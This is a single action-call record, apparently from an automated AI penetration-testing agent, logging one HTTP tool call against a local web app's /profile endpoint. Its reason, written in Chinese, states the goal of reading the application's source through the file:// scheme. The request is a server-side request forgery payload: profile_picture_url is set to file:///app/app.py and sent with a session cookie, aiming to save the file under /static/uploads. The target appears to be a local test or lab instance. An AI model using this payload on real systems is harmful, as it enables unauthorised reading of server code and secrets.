# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 file:// 协议读取应用源码，若成功保存到 /static/uploads 即可获取真实校验逻辑","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"file:///app/app.py"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Odg.7EDOgq-C4i_WRbsZYPL0_adct0Q"},"keyword":"Current Profile Picture|Failed","max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_file_scheme"}
```

